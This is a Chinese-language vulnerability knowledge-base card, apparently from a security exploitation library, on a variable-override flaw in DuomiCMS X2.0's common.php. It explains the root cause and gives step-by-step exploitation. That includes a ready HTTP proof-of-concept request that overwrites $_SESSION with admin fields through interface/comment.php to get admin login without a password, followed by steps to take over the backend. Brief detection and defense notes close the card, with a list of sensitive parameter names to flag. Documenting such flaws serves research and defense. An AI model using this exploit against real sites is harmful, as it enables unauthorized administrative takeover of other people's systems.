---
id: web-generic-auth-duomicms-variable-override-session-forge
title: DuomiCMS X2.0 common.php 遍历 $$_request 变量覆盖：构造 _SESSION[duomi_admin_*] 参数直接伪造管理员会话
type: scenario
domain: web
path: web/generic/auth
technique: duomicms-variable-override-session-forge
tags:
- php
- duomicms
- cms
- variable-override
- session
- auth-bypass
- register-globals
cve: []
severity: high
confidence: high
affected_versions: DuomiCMS X2.0
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V894
  verified_at: '2026-11-17T07:08:15+08:00'
  notes: 已对照原文与截图核对：img57 common.php foreach($_GET/$_POST/$_COOKIE as $request) 内 $$request 与 ${} 覆盖；img58 check.admin.php 读取 userID/groupid 写 $_SESSION；img59 var_dump 显示 duomi_ckstr/duomi_ckstr_last/duomi_admin_id/duomi_group_id/duomi_admin_name；img60 comment.php session_start() 后 require ../duomiphp/common.php；img61 GET _SESSION[duomi_group_id]=1&_SESSION[duomi_admin_id]=1&_SESSION[duomi_admin_name]=admin，与卡内 PoC 一致。affected_versions 按原文 X2.0 设置。判重：与 beescms extract 覆盖、session 文件读写等卡实现/产品不同，dedup 全 new，dup-scan 无本卡 pair。未复现。
url: /docs/web/generic/auth/web-generic-auth-duomicms-variable-override-session-forge/
draft: false
kb_aliases:
- DuomiCMS 变量覆盖
- $$_request 覆盖
- 伪造管理员 session
- _SESSION[duomi_admin_id]
- duomicms 越权登录
---

## 一句话结论

DuomiCMS X2.0 的 `common.php` 把 `_GET`、`_POST`、`_COOKIE` 三个数组逐一 `foreach($$request as $k=>$v) ${$k} = _RunMagicQuotes($v)`，用户可用 `_SESSION[duomi_admin_id]=1&_SESSION[duomi_group_id]=1&_SESSION[duomi_admin_name]=admin` 这样的参数覆盖 `$_SESSION` 中的管理员标识；在任何"先 `session_start()` 再 include `common.php`"的入口（如 `interface/comment.php`）请求该参数，就能免密成为管理员。

## 原理

- **可变变量覆盖**：`foreach(Array('_GET','_POST','_COOKIE') as $request){ foreach($$request as $k=>$v) ${$k} = _RunMagicQuotes($v); }`。当 `$request='_GET'` 时 `$$request` 是 `$_GET`；内层 `$k` 为用户传入的键名，`${$k}` 即以该键名创建/覆盖全局变量。
- **覆盖超全局数组**：传入键名 `_SESSION`（即 `?_SESSION[duomi_admin_id]=1...`）时，`${$k}` 得到 `$_SESSION`，赋值 `$_SESSION = array('duomi_admin_id'=>'1', ...)` 直接替换整个会话数组。`_RunMagicQuotes` 只做转义，不影响数组结构。
- **管理员判定字段**：应用后台鉴权（`check.admin.php`）读取 `$_SESSION['duomi_admin_id']`、`duomi_group_id`、`duomi_admin_name` 判断管理员身份；三者由攻击者一次性写入，即通过鉴权。
- **为什么需要入口**：变量覆盖发生在 `common.php` 被 include 时；`$_SESSION` 必须在 `session_start()` 之后才有效。`interface/comment.php` 先 `session_start()` 再 `require_once('../duomiphp/common.php')`，请求该文件时覆盖结果写入真实会话，之后访问后台即带管理员身份。
- **为什么可行**：PHP 未开启 `register_globals` 也没关系——这段代码自己实现了"注册变量"，且没有对 `_SESSION` 等敏感键名做黑名单。

## 触发条件

- 目标为 DuomiCMS X2.0（原文标注），`common.php` 中的变量覆盖代码存在。
- 存在"先 `session_start()` 后 include `common.php`"的前台入口（如 `interface/comment.php`），且无需登录即可访问。
- PHP 会话 Cookie 可用（攻击者自己的 PHPSESSID 即可）。
- 应用鉴权只依赖 `$_SESSION` 中的 `duomi_admin_*` 字段，未做其他二次校验（如 IP 绑定、签名）。

## 利用步骤

1. 访问任意会启动会话的入口（如首页）拿到 `PHPSESSID`。
2. 请求 `interface/comment.php` 并附带覆盖参数（GET/POST/COOKIE 任选，数组形式）：
   `?_SESSION[duomi_admin_id]=1&_SESSION[duomi_group_id]=1&_SESSION[duomi_admin_name]=admin`
3. 该文件执行 `session_start()` 后 include `common.php`，变量覆盖把 `$_SESSION` 替换为管理员字段并持久化到会话。
4. 携带同一 `PHPSESSID` 访问后台（如 `/admin/`），鉴权读取到 `duomi_admin_id=1` 即判定为管理员。
5. 在后台执行部署/模板编辑/文件管理等工作，完成接管。
6. 若不确定字段名，可本地登录管理员后 `var_dump($_SESSION)` 获取（原文截图：`duomi_ckstr`、`duomi_ckstr_last`、`duomi_admin_id`、`duomi_group_id`、`duomi_admin_name`）。

## PoC

```http
GET /duomicms/interface/comment.php?_SESSION[duomi_group_id]=1&_SESSION[duomi_admin_id]=1&_SESSION[duomi_admin_name]=admin HTTP/1.1
Host: target
Cookie: PHPSESSID=<攻击者会话>
```

之后用同一 Cookie 访问后台页面即显示已登录管理员。原文对照的本地管理员会话结构：

```
array(5) { ["duomi_ckstr"]=> "hojp" ["duomi_ckstr_last"]=> ""
           ["duomi_admin_id"]=> "1" ["duomi_group_id"]=> "1" ["duomi_admin_name"]=> "admin" }
```

## 变体与关联

- 同类变量覆盖（`extract($_REQUEST)`、`parse_str`、`$$k`、`foreach($_GET as $k=>$v)`）可覆盖任意全局/超全局变量；若覆盖 `$db`/`$cfg` 还可做配置注入。
- 覆盖 `$_SESSION` 伪造身份的通用思路在库内其他 auth 卡中有类似入口（Token/字段信任）。
- 若入口在 `session_start()` 之前 include，覆盖只影响当前请求的 `$_SESSION` 变量（未持久化），需寻找 session 已启动的入口。

## 检测与防御

- 检测：请求参数键名以 `_SESSION`、`_GET`、`_POST`、`_COOKIE`、`GLOBALS` 开头并带数组下标；同一会话先请求 comment.php 后立即访问后台的异常序列。
- 防御：删除自实现的变量注册逻辑（使用 `$_GET`/`$_POST` 明确取值）；禁止 `_SESSION`/`GLOBALS` 等敏感键名；后台鉴权增加会话指纹（IP/UA 绑定）与二次校验；升级到修复版本。
